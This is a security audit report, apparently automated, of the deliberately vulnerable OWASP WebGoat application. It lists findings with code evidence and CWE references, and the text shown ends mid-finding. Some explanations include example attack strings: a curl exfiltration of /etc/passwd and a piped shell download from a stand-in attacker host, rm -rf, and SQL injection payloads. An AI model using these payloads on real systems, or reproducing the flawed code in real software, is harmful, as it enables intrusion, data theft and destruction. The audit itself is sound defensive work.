
## .github/workflows/build.yml

### [MEDIUM] Mutable GitHub Action Tags Enable Supply-Chain Compromise

- **File**: `.github/workflows/build.yml:19,21,29,31`
- **CWE**: CWE-829 (Inclusion of Functionality from Untrusted Control Sphere)
- **Evidence**:
```yaml
              -   name: Checkout git repository
                  uses: actions/checkout@v7
              -   name: Setup python
                  uses: actions/setup-python@v7
              ...
              -   name: Pre-commit checks
                  uses: pre-commit/action@v3.0.1
              -   name: pre-commit-c-lite
                  uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: All third-party actions are pinned to **mutable tags** (`@v7`, `@v3.0.1`, `@v1.2.0`) rather than immutable commit SHAs. If any of these action repositories are compromised (e.g., via a maintainer account takeover or a force-push to a tag), the attacker's code executes with access to the repository's secrets, source code, and any `GITHUB_TOKEN` permissions. An attacker could exfiltrate secrets, inject backdoors into the build, or pivot to other repositories. Pinning to full commit SHAs (e.g., `actions/checkout@<commit-sha>`) prevents this class of supply-chain attack.

## .github/workflows/release.yml

### [HIGH] Script Injection via Unsanitized Tag Name in Shell Commands

- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-94 (Improper Control of Generation of Code / Code Injection)
- **Evidence**:
```yaml
      - name: "Set labels for ${{ github.ref }}"
        run: |
          echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
          WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
          echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
- **Explanation**: The `${{ github.ref_name }}` expression is interpolated directly into the shell script body without sanitization. While the workflow is restricted to the `WebGoat/WebGoat` repository, anyone with write access to the repository (or a maintainer tricked into approving a malicious tag) can create a tag whose name contains shell metacharacters (e.g., `v1.0"; curl attacker.com/exfil?d=$(cat /etc/passwd); #`). This injected code executes with the workflow's permissions, gaining access to `secrets.GITHUB_TOKEN`, `secrets.DOCKERHUB_USERNAME`, and `secrets.DOCKERHUB_TOKEN`. The same pattern recurs at lines 30, 42, 68, 71, 81, 84, 117, and 124.

---

### [MEDIUM] Mutable Action Tags Enable Supply-Chain Compromise

- **File**: `.github/workflows/release.yml:16`
- **CWE**: CWE-829 (Inclusion of Functionality from Untrusted Control Sphere)
- **Evidence**:
```yaml
      - uses: actions/checkout@v7
```
- **Explanation**: Multiple third-party actions are referenced by mutable tags (`actions/checkout@v7`, `softprops/action-gh-release@v3`, `docker/login-action@v4.7.0`, `docker/build-push-action@v7.3.0`, `devops-infra/action-commit-push@v1.5.0`, `devops-infra/action-pull-request@v1.4.0`). Tags in GitHub repositories can be moved to point to different commits. If any upstream action repository is compromised or a tag is force-pushed, the workflow will silently execute attacker-controlled code with access to repository secrets and write permissions. Pinning actions to full commit SHAs eliminates this risk.

---

### [MEDIUM] Overly Broad `contents: write` Permission on Release Job

- **File**: `.github/workflows/release.yml:12`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```yaml
    permissions:
        contents: write
```
- **Explanation**: The `release` job is granted `contents: write` but only needs it for the `softprops/action-gh-release` step. If any earlier step (e.g., the Maven build or the shell-injection-vulnerable script at line 24) is compromised, the attacker gains permission to modify repository contents (push code, modify tags, alter releases). The permission should be scoped to the individual step that requires it, or the job should use the minimum necessary permissions.

## Dockerfile

### [MEDIUM] Excessive JVM `--add-opens` flags weaken encapsulation

- **File**: `Dockerfile:25`
- **CWE**: CWE-693 (Protection Mechanism Failure)
- **Evidence**:
```
    "--add-opens", "java.base/java.lang=ALL-UNNAMED", \
    "--add-opens", "java.base/java.util=ALL-UNNAMED", \
    "--add-opens", "java.base/java.lang.reflect=ALL-UNNAMED", \
    "--add-opens", "java.base/java.text=ALL-UNNAMED", \
    "--add-opens", "java.desktop/java.beans=ALL-UNNAMED", \
    "--add-opens", "java.desktop/java.awt.font=ALL-UNNAMED", \
    "--add-opens", "java.base/sun.nio.ch=ALL-UNNAMED", \
    "--add-opens", "java.base/java.io=ALL-UNNAMED", \
    "--add-opens", "java.base/java.util=ALL-UNNAMED", \
    "--add-opens", "java.base/sun.nio.ch=ALL-UNNAMED", \
    "--add-opens", "java.base/java.io=ALL-UNNAMED", \
```
- **Explanation**: The `--add-opens` flags grant deep reflective access to critical internal JDK packages (`java.lang`, `java.lang.reflect`, `sun.nio.ch`, `java.io`, etc.) for all unnamed modules. If an attacker achieves code execution within the application (e.g., via a deserialization gadget chain, expression language injection, or any other RCE vector), these flags remove the module-system barriers that would otherwise restrict what internal APIs the attacker's code can reach. This significantly amplifies the impact of any code-execution vulnerability by enabling access to low-level I/O, class-loading, and reflection internals. Additionally, `java.base/java.util` and `java.base/sun.nio.ch` and `java.base/java.io` are each opened twice (lines 26/33, 31/34, 32/35), indicating a lack of review discipline.

---

### [LOW] Wildcard COPY may include unintended artifacts

- **File**: `Dockerfile:14`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```
COPY --chown=webgoat target/webgoat-*.jar /home/webgoat/webgoat.jar
```
- **Explanation**: The glob pattern `webgoat-*.jar` can match multiple JAR files in the `target/` directory (e.g., `webgoat-8.2.4-SNAPSHOT-tests.jar`, `webgoat-8.2.4-SNAPSHOT-sources.jar`, or a maliciously named JAR). When multiple files match, Docker's `COPY` with a wildcard into a non-directory destination will fail or, depending on the build context, may include an unintended artifact. An attacker who can influence the build context (e.g., via a compromised CI step or a pull request adding a crafted JAR) could replace the application binary. Using an exact filename or a checksum-verified copy would eliminate this risk.

## pom.xml

### [HIGH] Vulnerable XStream Library Version (Insecure Deserialization)
- **File**: `pom.xml:112`
- **CWE**: CWE-502
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
```
- **Explanation**: XStream 1.4.5 is vulnerable to multiple remote code execution (RCE) exploits via insecure deserialization of crafted XML payloads. Although the project description states it is "deliberately insecure," this version has numerous known CVEs (CVE-2021-21344 through CVE-2021-39154, and others) that allow arbitrary code execution. Even in an educational context, if deployed beyond the intended isolated environment, these vulnerabilities are directly exploitable.

---

### [HIGH] Vulnerable jjwt Library Version (Weak JWT Implementation)
- **File**: `pom.xml:80`
- **CWE**: CWE-347
- **Evidence**:
```
<jjwt.version>0.9.1</jjwt.version>
```
- **Explanation**: JJWT 0.9.1 is an extremely outdated version (released ~2016) that lacks support for modern JWT algorithms and security best practices. It does not enforce algorithm validation, making tokens vulnerable to algorithm confusion attacks (e.g., `alg: none` or RS256→HS256 downgrade). It also lacks proper key management APIs, encouraging weak secret handling. An attacker can forge or bypass JWT-based authentication.

---

### [MEDIUM] Outdated commons-collections Version with Known Deserialization Gadget
- **File**: `pom.xml:71`
- **CWE**: CWE-502
- **Evidence**:
```
<commons-collections.version>3.2.1</commons-collections.version>
```
- **Explanation**: While 3.2.1 added some serialization protections, `commons-collections` 3.x is the canonical source of Java deserialization gadget chains (e.g., `InvokerTransformer`, `ConstantTransformer`). If any other component in the application deserializes untrusted data, this library provides the building blocks for RCE. The comment "do not update necessary for lesson" confirms this is intentionally left vulnerable, but it remains a real exploitable weakness in any deployment context.

---

### [MEDIUM] Outdated commons-text Version (Potential Vulnerability)
- **File**: `pom.xml:75`
- **CWE**: CWE-1333
- **Evidence**:
```
<commons-text.version>1.15.0</commons-text.version>
```
- **Explanation**: Apache Commons Text versions prior to 1.10.0 were vulnerable to CVE-2022-42889 ("Text4Shell"), which allowed arbitrary code execution through string interpolation with default lookup strategies. While 1.15.0 should be patched, the presence of this dependency in a "deliberately insecure" application alongside other vulnerable libraries increases the attack surface. If the version property is overridden or the dependency is resolved differently in a transitive context, the vulnerable version could be used.

---

### [LOW] Overly Permissive JVM Module Access in Build Configuration
- **File**: `pom.xml:560`
- **CWE**: CWE-250
- **Evidence**:
```
<argLine>--enable-native-access=ALL-UNNAMED --add-opens java.base/sun.nio.ch=ALL-UNNAMED --add-opens
              java.base/java.io=ALL-UNNAMED
              --add-opens java.base/sun.nio.ch=ALL-UNNAMED --add-opens java.base/java.io=ALL-UNNAMED
              --add-opens java.base/java.util=ALL-UNNAMED --add-opens java.base/java.lang.reflect=ALL-UNNAMED
              --add-opens java.base/java.text=ALL-UNNAMED --add-opens java.desktop/java.awt.font=ALL-UNNAMED
              --add-opens=java.base/sun.nio.ch=ALL-UNNAMED --add-opens=java.base/java.io=ALL-UNNAMED</argLine>
```
- **Explanation**: The `--add-opens` and `--enable-native-access=ALL-UNNAMED` flags grant unrestricted reflective access to internal JDK modules for all unnamed modules. This weakens Java's module system encapsulation, making it easier for exploited code (e.g., via deserialization gadgets) to access internal APIs that would otherwise be restricted, potentially escalating the impact of other vulnerabilities.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] OS Command Injection via Insecure Deserialization
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-78
- **Evidence**:
```java
  // condition is here to prevent you from destroying the goat altogether
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The `readObject` method, which is automatically invoked during Java deserialization, executes an operating system command using `Runtime.getRuntime().exec(taskAction)`. The `taskAction` field is populated directly from the serialized byte stream. An attacker can craft a malicious serialized `VulnerableTaskHolder` object where `taskAction` is set to a command starting with "sleep" or "ping" (e.g., `ping -c 1 ; curl attacker.com/shell.sh | sh` or `sleep 1 && rm -rf /`). When the application deserializes this object, the arbitrary command is executed with the privileges of the application.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [CRITICAL] Use of NoOpPasswordEncoder (Plaintext Password Storage)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-327
- **Evidence**:
```java
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: The application uses `NoOpPasswordEncoder`, which stores and compares passwords in plaintext with no hashing or salting. Any attacker who gains access to the user store (via SQL injection, database breach, or backup exposure) immediately obtains all user credentials. Additionally, passwords transmitted during login are never hashed client-side, exposing them in transit if TLS is not enforced. A strong adaptive hashing algorithm such as BCrypt, Argon2, or PBKDF2 should be used instead.

---

### [HIGH] CSRF Protection Disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```java
      .csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is globally disabled. An attacker can craft a malicious page that, when visited by an authenticated user, causes the browser to issue state-changing requests (e.g., POST `/mail`, lesson actions, account modifications) without the user's knowledge or consent. Since the application uses cookie-based session management (JSESSIONID), all authenticated endpoints are vulnerable to cross-site request forgery.

---

### [HIGH] All Security Response Headers Disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```java
      .headers(headers -> headers.disable())
```
- **Explanation**: Disabling all security headers removes protections including `X-Content-Type-Options` (MIME sniffing), `X-Frame-Options` (clickjacking), `X-XSS-Protection`, `Strict-Transport-Security` (downgrade attacks), `Content-Security-Policy` (XSS/data injection), and `Cache-Control` (sensitive data caching). An attacker can exploit the absence of `X-Frame-Options` to perform clickjacking, or leverage MIME sniffing to execute uploaded content.

---

### [MEDIUM] Spring Boot Actuator Endpoints Exposed Without Authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306
- **Evidence**:
```java
              auth.requestMatchers(
                      "/favicon.ico",
                      "/css/**",
                      "/images/**",
                      "/js/**",
                      "/fonts/**",
                      "/plugins/**",
                      "/proxy.pac",
                      "/registration",
                      "/register.mvc",
                      "/actuator/**")
                  .permitAll()
```
- **Explanation**: The `/actuator/**` path pattern is permitted without authentication. Spring Boot Actuator endpoints can expose sensitive runtime information such as environment variables (including secrets and database credentials), heap dumps, thread dumps, configuration properties, and health details. An unauthenticated attacker can access `/actuator/env`, `/actuator/heapdump`, or `/actuator/configprops` to harvest credentials and internal architecture details for further attacks.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [CRITICAL] Broken Access Control – Unauthenticated Mass Deletion of All Emails

- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-862
- **Evidence**:
```java
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The `deleteAllMail` endpoint has no authorization check and no filtering by the authenticated user. It calls `mailboxRepository.deleteAll()`, which deletes **every** email in the database for **all** users. Any user (or, depending on global security configuration, potentially an unauthenticated attacker) can send a `DELETE /mail` request to wipe the entire mailbox system. This is a destructive action with no ownership validation.

---

### [HIGH] Broken Access Control – Unauthenticated Email Injection

- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-862
- **Evidence**:
```java
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
    // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The `sendEmail` endpoint accepts a fully user-controlled `Email` object (including the `recipient` field) and persists it without any authorization or ownership check. An attacker can send emails to **any** user by specifying an arbitrary recipient, enabling targeted phishing or social-engineering attacks within the application. There is no validation that the sender is allowed to send mail, nor any rate limiting.

---

### [MEDIUM] Broken Access Control – Information Disclosure via Shared "anonymous" Mailbox

- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:36`
- **CWE**: CWE-284
- **Evidence**:
```java
    String username = (null != authentication) ? authentication.getName() : "anonymous";
```
- **Explanation**: When no authentication is present, the controller falls back to the username `"anonymous"` and returns all emails addressed to that user. If any lesson or process sends mail to `"anonymous"`, any unauthenticated visitor to `/mail` can read those messages. The same fallback exists in the `/mail/count` endpoint (line 54). This creates a shared, world-readable mailbox that leaks potentially sensitive lesson data to anyone.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [CRITICAL] SQL Injection via Unparameterized Schema Creation

- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The `username` value is directly concatenated into a SQL `CREATE SCHEMA` statement without any sanitization or parameterization. An attacker who controls the username (e.g., during registration via `addUser`) can inject arbitrary SQL by including a double-quote and additional SQL statements. For example, a username like `test" authorization dba; DROP SCHEMA public CASCADE; --` would break out of the schema name context and execute destructive SQL. Since `jdbcTemplate.execute()` runs the full string as a statement, this allows arbitrary SQL execution with the privileges of the `dba` user, potentially leading to full database compromise including data exfiltration, data destruction, or privilege escalation.

### [HIGH] Insecure Password Storage Using NoOpPasswordEncoder

- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94`
- **CWE**: CWE-916
- **Evidence**:
```java
/**
 * Resets the password of an existing user.
 *
 * @param username the username whose password should be reset
 * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
 *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
 * @throws UsernameNotFoundException when the user does not exist
 */
public void resetPassword(String username, String newPassword) {
  WebGoatUser existing = userRepository.findByUsername(username);
  if (existing == null) {
    throw new UsernameNotFoundException("User not found: " + username);
  }
  userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
}
```
- **Explanation**: Passwords are stored in plain text using `NoOpPasswordEncoder` (as documented in the Javadoc). If the database is compromised through any means (SQL injection, backup exposure, etc.), all user passwords are immediately exposed in cleartext. This also means users cannot benefit from password reuse protection, and any password reuse across systems is directly exploitable. The `addUser` method at line 47 similarly stores passwords without hashing.

### [MEDIUM] User Enumeration via Verbose Error Messages

- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:97`
- **CWE**: CWE-204
- **Evidence**:
```java
throw new UsernameNotFoundException("User not found: " + username);
```
- **Explanation**: The `resetPassword` method includes the requested username in the exception message, which can be surfaced to the caller. An attacker can use this to determine which usernames are valid in the system by observing whether the "User not found" error is returned. This facilitates targeted attacks such as credential stuffing or social engineering. Note that `loadUserByUsername` at line 35 uses a generic message ("User not found") without the username, making this inconsistency particularly exploitable if the `resetPassword` exception is exposed through an API endpoint.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Broken Authentication via Missing Key Bypass in `verifyAccount`

- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java`:57
- **CWE**: CWE-287
- **Evidence**:
```java
  public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    // short circuit if no questions are submitted
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
  }
```
- **Explanation**: The `verifyAccount` method only validates the answer for a security question **if** the corresponding key is present in the submitted map (`containsKey` check). An attacker can bypass authentication by submitting a map that contains the correct number of entries (size == 2) but uses **arbitrary or empty keys** (e.g., `{"foo": "bar", "baz": "qux"}`). Since neither `"secQuestion0"` nor `"secQuestion1"` is present, both `if` blocks are skipped entirely, and the method returns `true`, granting unauthorized access. Additionally, the `userId` parameter is completely ignored — the method always validates against the single hardcoded `verifyUserId`, meaning any user ID can be used to attempt verification.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [CRITICAL] SQL Injection via String Concatenation in PreparedStatement

- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:44`
- **CWE**: CWE-89
- **Evidence**:
```java
    PreparedStatement statement =
        connection.prepareStatement(
            "select password from challenge_users where userid = '"
                + username_login
                + "' and password = '"
                + password_login
                + "'");
```
- **Explanation**: The `username_login` and `password_login` request parameters are concatenated directly into the SQL query string instead of being bound via `PreparedStatement.setXXX()` parameter placeholders (`?`). Although a `PreparedStatement` object is used, the query is fully constructed through string concatenation before being passed to `prepareStatement()`, which completely defeats the purpose of parameterized queries. An attacker can inject arbitrary SQL through either parameter (e.g., `' OR '1'='1' --` as the password) to bypass authentication, extract data from other tables, or modify/delete database contents. The only mitigation is the check that `username_login` equals `"Larry"`, but the `password_login` parameter remains fully injectable, allowing an attacker to authenticate as any user or exfiltrate data without knowing the correct password.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] RSA Key Generation with Small Fermat Prime Public Exponent

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:29-42`
- **CWE**: CWE-326
- **Evidence**:
```java
  private static final BigInteger[] FERMAT_PRIMES = {
    BigInteger.valueOf(3),
    BigInteger.valueOf(5),
    BigInteger.valueOf(17),
    BigInteger.valueOf(257),
    BigInteger.valueOf(65537)
  };

  public static KeyPair generateKeyPair()
      throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {
    KeyPairGenerator keyPairGenerator = KeyPairGenerator.getInstance("RSA");
    RSAKeyGenParameterSpec kpgSpec =
        new RSAKeyGenParameterSpec(
            2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The `generateKeyPair()` method randomly selects a public exponent from a set of Fermat primes that includes `3` and `5`. These are cryptographically weak public exponents. An exponent of 3 is vulnerable to low-exponent attacks (e.g., Coppersmith's attack) when messages are padded with low entropy or repeated across multiple recipients. An exponent of 5 is similarly weak. If an attacker obtains signatures generated with such keys, they may be able to recover the original message or factor the modulus under certain conditions, compromising the confidentiality and integrity of the RSA-protected data.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of Insecure Random Number Generator (java.util.Random)

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-330
- **Evidence**:
```java
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is a linear congruential generator that is not cryptographically secure. Its internal state can be reconstructed from a small number of observed outputs. An attacker who can observe multiple generated secrets (e.g., across sessions or by triggering the endpoint repeatedly) can predict future secret selections. The same issue appears at line 55. `java.security.SecureRandom` should be used instead.

### [MEDIUM] Use of Broken Cryptographic Hash Algorithm (MD5)

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-328
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: MD5 is cryptographically broken and vulnerable to collision attacks. An attacker can find two different inputs that produce the same MD5 hash, and for short/low-entropy inputs like those in `SECRETS`, the hash can be trivially reversed via rainbow tables or brute-force. The resulting hash is returned directly to the client (line 46), allowing immediate offline reversal.

### [MEDIUM] Hardcoded Secrets in Source Code

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: The secrets are hardcoded as a public static constant in the source code. Anyone with access to the source (or the compiled bytecode) can read all possible secret values. An attacker can simply reverse the MD5/SHA-256 hashes to confirm which secret was chosen, or directly submit any of these known values. This completely undermines the purpose of hashing as a protective measure.

### [LOW] Sensitive Secrets Stored in Session Attributes

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:44`
- **CWE**: CWE-522
- **Evidence**:
```java
request.getSession().setAttribute("md5Secret", secret);
```
- **Explanation**: The plaintext secret is stored in the HTTP session alongside its hash (line 44 for MD5, line 58 for SHA-256). If an attacker gains access to session data through session fixation, session hijacking, session side-channel attacks, or debug endpoints, they can directly read the plaintext secret without needing to reverse the hash at all.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Insecure Deserialization of Untrusted User Input

- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
  try (ObjectInputStream ois =
      new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
    before = System.currentTimeMillis();
    Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter is Base64-decoded and directly deserialized via `ObjectInputStream.readObject()` without any class filtering, allowlisting, or integrity verification. An attacker can supply a crafted serialized payload that triggers arbitrary code execution through gadget chains present on the classpath (e.g., using libraries like Commons Collections, Spring, or other deserialization gadgets). This leads to **Remote Code Execution (RCE)** on the server. The attacker simply sends a malicious serialized Java object as the `token` parameter, and the server will deserialize it, executing any code embedded in the gadget chain during the `readObject()` call.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable Session ID Generation

- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-330
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
// ...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are generated from a monotonically incrementing counter (`++id`) combined with a timestamp (`Instant.now().toEpochMilli()`). The initial seed uses `java.util.Random`, which is a linear congruential generator whose internal state can be reconstructed from a small number of observed outputs. An attacker who observes a few session IDs can: (1) predict the next counter value exactly (it simply increments by 1), and (2) narrow the timestamp to a small range. This makes session IDs trivially guessable, enabling session hijacking.

### [HIGH] Session Fixation — No Session ID Regeneration on Authentication

- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:35`
- **CWE**: CWE-384
- **Evidence**:
```java
@Override
public Authentication authenticate(Authentication authentication) {
  if (authentication == null) {
    return AUTHENTICATION_SUPPLIER.get();
  }

  if (StringUtils.isNotEmpty(authentication.getId())
      && sessions.contains(authentication.getId())) {
    authentication.setAuthenticated(true);
    return authentication;
  }

  if (StringUtils.isEmpty(authentication.getId())) {
    authentication.setId(GENERATE_SESSION_ID.get());
  }

  authorizedUserAutoLogin();

  return authentication;
}
```
- **Explanation**: When a user presents a session ID that is already in the `sessions` queue, the method immediately marks it as authenticated (line 42) without regenerating the session ID. An attacker can fixate a known session ID (e.g., by injecting it into a victim's cookie or URL), wait for the victim to authenticate under that ID, and then reuse the same ID to impersonate the authenticated victim. The session identifier should be rotated upon privilege escalation.

### [MEDIUM] Use of Non-Cryptographic Random Number Generator

- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-338
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
```
- **Explanation**: `java.util.Random` is a 48-bit LCG that is not cryptographically secure. Its entire internal state can be recovered from approximately 2–3 consecutive outputs. An attacker who obtains a few session IDs (or can influence their generation) can reconstruct the seed and predict all future session IDs, leading to full session hijacking. A `java.security.SecureRandom` instance should be used for any security-sensitive value.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) – Missing Authorization on Profile Update

- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java`:40-51
- **CWE**: CWE-639
- **Evidence**:
```java
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  // Certain roles can sometimes edit others' profiles, but we shouldn't just assume that and let
  // everyone, right?
  // Except that this is a vulnerable app ... so we will
  UserProfile currentUserProfile = new UserProfile(userId);
```
- **Explanation**: The endpoint accepts a `userId` path variable and uses it directly to construct a profile object and perform an update without verifying that the authenticated user (`authUserId`) is authorized to modify the profile of the requested `userId`. An attacker can supply any arbitrary `userId` in the URL path (e.g., `/IDOR/profile/12345`) to read or modify another user's profile data (color, role). The code explicitly acknowledges the missing authorization check in the comments. This allows horizontal privilege escalation where any authenticated user can edit any other user's profile by simply changing the `userId` in the request path.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [MEDIUM] Insecure Direct Object Reference (IDOR) – Missing Authorization Check

- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java`:43
- **CWE**: CWE-639
- **Evidence**:
```java
  @GetMapping(
      path = "/IDOR/profile/{userId}",
      produces = {"application/json"})
  @ResponseBody
  public AttackResult completed(@PathVariable("userId") String userId) {

    Object obj = userSessionData.getValue("idor-authenticated-as");
    if (obj != null && obj.equals("tom")) {
      // going to use session auth to view this one
      String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
      if (userId != null && !userId.equals(authUserId)) {
        // on the right track
        UserProfile requestedProfile = new UserProfile(userId);
        // secure code would ensure there was a horizontal access control check prior to dishing up
        // the requested profile
        if (requestedProfile.getUserId() != null
            && requestedProfile.getUserId().equals("2342388")) {
          return success(this)
              .feedback("idor.view.profile.success")
              .output(requestedProfile.profileToMap().toString())
              .build();
```
- **Explanation**: The endpoint `/IDOR/profile/{userId}` accepts a user-supplied `userId` path variable and directly uses it to construct a `UserProfile` object and return its data, without verifying that the authenticated user is authorized to view the requested profile. An attacker can enumerate or guess arbitrary `userId` values and retrieve other users' profile information. The code comment on line 52–53 explicitly acknowledges the missing horizontal access control check. While this is an intentionally vulnerable lesson in WebGoat, the pattern represents a real IDOR vulnerability class (CWE-639) where authorization decisions are based solely on user-supplied input rather than server-side access control enforcement.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [CRITICAL] Hardcoded Cryptographic Signing Key

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java`:46
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
   45    public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
   46    private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The secret key used to sign and verify JWTs (`JWT_PASSWORD`) is hardcoded directly in the source code. An attacker with access to the source code (or who can extract it from the compiled binary) can use this key to forge valid JWT tokens for any user, including administrative users, completely bypassing authentication and authorization controls.

### [HIGH] Insecure Deserialization / Authentication Bypass via Expired Token

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java`:124
- **CWE**: CWE-565 (Reliance on Cookies without Integrity and Validation) / CWE-347 (Improper Verification of Cryptographic Signature)
- **Evidence**:
```java
  119      try {
  120        Jwt<Header, Claims> jwt =
  121            Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
